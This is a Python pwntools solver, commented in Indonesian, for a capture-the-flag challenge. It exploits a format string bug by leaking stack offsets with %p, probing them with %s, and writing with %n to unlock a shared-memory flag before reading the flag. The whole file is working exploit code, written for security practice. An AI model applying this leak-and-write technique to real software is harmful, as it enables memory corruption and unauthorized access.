#!/usr/bin/env python3
#zzz
"""
Solver untuk "Misteri Susu Fapet IPB" - Format String Vulnerability (CWE-134)

Bug ada di menu() case 2: printf(buf) tanpa format specifier, buf dari user.
punya_kunci (int*, mmap MAP_SHARED) ada di stack frame yang SAMA dengan
printf(buf), jadi reachable via %N$p / %N$s / %N$n. Offset-nya RANDOM tiap
koneksi (karena VLA junk[] di awal menu()), jadi solver WAJIB probing ulang
setiap sesi -- tapi dalam SATU sesi offsetnya konstan (menu() cuma dipanggil
sekali, loop-nya di dalam while(1)).

Alur:
  1. Dump offset %p dalam beberapa chunk (dibatasi buf[128]).
  2. Filter kandidat: buang (nil), buang < 9 hex digit, buang stack
     (7ffd/7ffe/7fff), prioritaskan yang page-aligned (berakhiran "000" --
     ciri alamat hasil mmap).
  3. Validasi tiap kandidat pakai %N$s: kalau hasilnya STRING KOSONG,
     itu KEMUNGKINAN punya_kunci (isinya int 0 -> %s ketemu null byte
     langsung). Kalau muncul "Pesan dibatalkan." -> child crash -> skip.
     CATATAN: %s kosong doang BUKAN jaminan -- offset lain yang kebetulan
     nunjuk ke memory yang juga lagi 0 bisa ikut lolos tes ini (false
     positive). Makanya WAJIB diverifikasi di langkah berikut.
  4. Tulis %n ke offset itu (AAAA%N$n -> nilai 4, yang penting bukan 0),
     lalu LANGSUNG verifikasi lewat menu 3. Kalau masih "terkunci", berarti
     false positive -- lanjut coba kandidat offset berikutnya (bukan nyerah).
     Ini aman diulang-ulang karena punya_kunci satu-satunya memory
     MAP_SHARED; nulis ke alamat lain yang salah cuma ngubah salinan
     private child process itu doang, gak numpang balik ke parent.
  5. Begitu menu 3 bener-bener konfirmasi kebuka, ambil flag via menu 4.

Pakai:
    python3 solve.py                              # lokal, process("./chall")
    python3 solve.py REMOTE HOST=1.2.3.4 PORT=1337 # remote, format pwntools args
    python3 solve.py 1.2.3.4 1337                  # remote, cara singkat (host port)
    python3 solve.py 1.2.3.4:1337                  # remote, cara singkat (host:port)
"""

from pwn import *
import re
import sys

exe_path = "./chall"
context.log_level = "info"

PROMPT = b"Pilihan: "
MAX_OFFSET_TRY = 80  # batas atas probing (naikin lagi kalau masih gak ketemu)


def start():
    # Cara 1: format resmi pwntools -> python3 solve.py REMOTE HOST=x PORT=y
    if args.REMOTE or args.HOST or args.PORT:
        host = args.HOST or "127.0.0.1"
        port = int(args.PORT or 1337)
        return remote(host, port)

    # Cara 2: shortcut -> python3 solve.py HOST PORT  atau  python3 solve.py HOST:PORT
    raw_argv = [a for a in sys.argv[1:] if "=" not in a and a.upper() != "REMOTE"]
    if len(raw_argv) == 1 and ":" in raw_argv[0]:
        host, port = raw_argv[0].rsplit(":", 1)
        return remote(host, int(port))
    if len(raw_argv) == 2:
        host, port = raw_argv
        return remote(host, int(port))

    # Default: proses lokal (butuh binary ./chall di folder yang sama)
    return process(exe_path)


def goto_prompt(io, timeout=10):
    out = io.recvuntil(PROMPT, timeout=timeout)
    if PROMPT not in out:
        log.error(
            f"Timeout {timeout}s nunggu prompt {PROMPT!r}. "
            f"Data yang kebaca sejauh ini: {out!r}"
        )
        raise TimeoutError("Tidak nemu prompt, cek koneksi / format output binary")
    return out


def pilih(io, n):
    # Prompt "Pilihan: " SUDAH dikonsumsi oleh goto_prompt() sebelumnya
    # (baik di awal main(), maupun di akhir kirim_pesan()/goto_prompt() lain).
    # Jadi di sini TINGGAL kirim pilihannya -- kalau pakai sendlineafter(PROMPT,...)
    # lagi, dia bakal nunggu teks "Pilihan: " yang udah kebaca duluan -> deadlock.
    io.sendline(str(n).encode())


def kirim_pesan(io, payload):
    """
    Kirim payload lewat menu 2. Return (pesan_text_or_None, crashed, raw).
    Pakai recvuntil(prompt) -- BUKAN recvline -- karena beberapa puts()
    di binary punya newline di depan ("\\nKulkas terkunci!"), yang bikin
    recvline doang kebaca baris kosong.
    """
    pilih(io, 2)
    io.sendlineafter(b"Tulis pesanmu: ", payload.encode())
    out = goto_prompt(io)
    crashed = b"Pesan dibatalkan." in out
    m = re.search(rb"Pesan kamu: (.*?)\r?\n", out)
    pesan = m.group(1).decode(errors="replace") if m else None
    return pesan, crashed, out


def dump_range(io, lo, hi):
    """Dump %p untuk offset [lo, hi] dalam satu kiriman (muat di buf[128])."""
    fmt = ".".join(f"%{i}$p" for i in range(lo, hi + 1))
    pesan, crashed, _ = kirim_pesan(io, fmt)
    if crashed or pesan is None:
        log.warning(f"Dump offset {lo}-{hi} gagal (crash/empty)")
        return {}
    parts = pesan.split(".")
    return {off: parts[i] for i, off in enumerate(range(lo, hi + 1)) if i < len(parts)}


def is_candidate(val):
    if not val or val == "(nil)" or not val.startswith("0x"):
        return False
    hexdigits = val[2:]
    if len(hexdigits) < 9:
        return False
    if hexdigits.startswith(("7ffd", "7ffe", "7fff")):
        return False
    return True


def cek_kulkas(io):
    """True kalau menu 3 bilang kuncinya udah kebuka (ground truth)."""
    pilih(io, 3)
    out3 = goto_prompt(io)
    return b"Kamu punya kunci" in out3


def coba_offset(io, off):
    """
    Satu kandidat: validasi %s (harus kosong), tulis %n, VERIFIKASI
    lewat menu 3 (ground truth -- %s kosong doang BISA false positive,
    karena bisa aja nunjuk ke pointer lain yang isinya kebetulan 0 juga).
    Return True kalau beneran berhasil buka kunci.
    """
    pesan, crashed, _ = kirim_pesan(io, f"%{off}$s")
    if crashed:
        log.info(f"  offset {off}: child crash pas %s, skip")
        return False
    if pesan != "":
        log.info(f"  offset {off}: bukan punya_kunci (isi={pesan!r})")
        return False

    log.info(f"  offset {off}: isi kosong, coba tulis %n ...")
    pesan, crashed, _ = kirim_pesan(io, f"AAAA%{off}$n")
    if crashed:
        log.info(f"  offset {off}: child crash pas %n, skip")
        return False

    if cek_kulkas(io):
        log.success(f"  offset {off}: TERVERIFIKASI -- kulkas kebuka!")
        return True

    log.info(f"  offset {off}: %s kosong tapi %n gak ngaruh (false positive, bukan punya_kunci)")
    return False


def cari_dan_buka_kunci(io):
    """
    Dump offset bertahap, coba tiap kandidat (%s -> %n -> verifikasi menu 3)
    sampai beneran ketemu yang bener. Gak berhenti di kandidat %s pertama
    yang kosong -- karena itu doang gak cukup buat mastiin itu punya_kunci.
    """
    all_dump = {}
    sudah_dicoba = set()
    lo = 1
    chunk = 20  # ~20 offset 2-digit muat di buf[128], lihat catatan desain

    while lo <= MAX_OFFSET_TRY:
        hi = min(lo + chunk - 1, MAX_OFFSET_TRY)
        log.info(f"Dumping offset {lo}-{hi} ...")
        all_dump.update(dump_range(io, lo, hi))
        lo = hi + 1

        candidates = [off for off, val in all_dump.items() if is_candidate(val)]
        # prioritaskan yang page-aligned (berakhiran "000", ciri mmap)
        candidates.sort(key=lambda o: not all_dump[o].endswith("000"))
        log.info(f"Kandidat sejauh ini: {[(o, all_dump[o]) for o in candidates]}")

        for off in candidates:
            if off in sudah_dicoba:
                continue
            sudah_dicoba.add(off)
            if coba_offset(io, off):
                return off

    return None


def main():
    io = start()
    goto_prompt(io)

    offset = cari_dan_buka_kunci(io)
    if offset is None:
        log.error("Gak ketemu offset punya_kunci sampai batas probing. Coba reconnect / naikkan MAX_OFFSET_TRY.")
        io.interactive()
        return

    log.success(f"Kunci kebuka beneran (offset {offset}), lanjut ambil flag...")

    # Ambil flag lewat menu 4
    pilih(io, 4)
    out4 = goto_prompt(io)

    m = re.search(rb"Flag: (.*?)\r?\n", out4)
    if m:
        log.success(f"FLAG: {m.group(1).decode()}")
    else:
        log.error("Flag gak ketemu di output menu 4:")
        log.info(out4.decode(errors="replace"))

    io.close()


if __name__ == "__main__":
    main()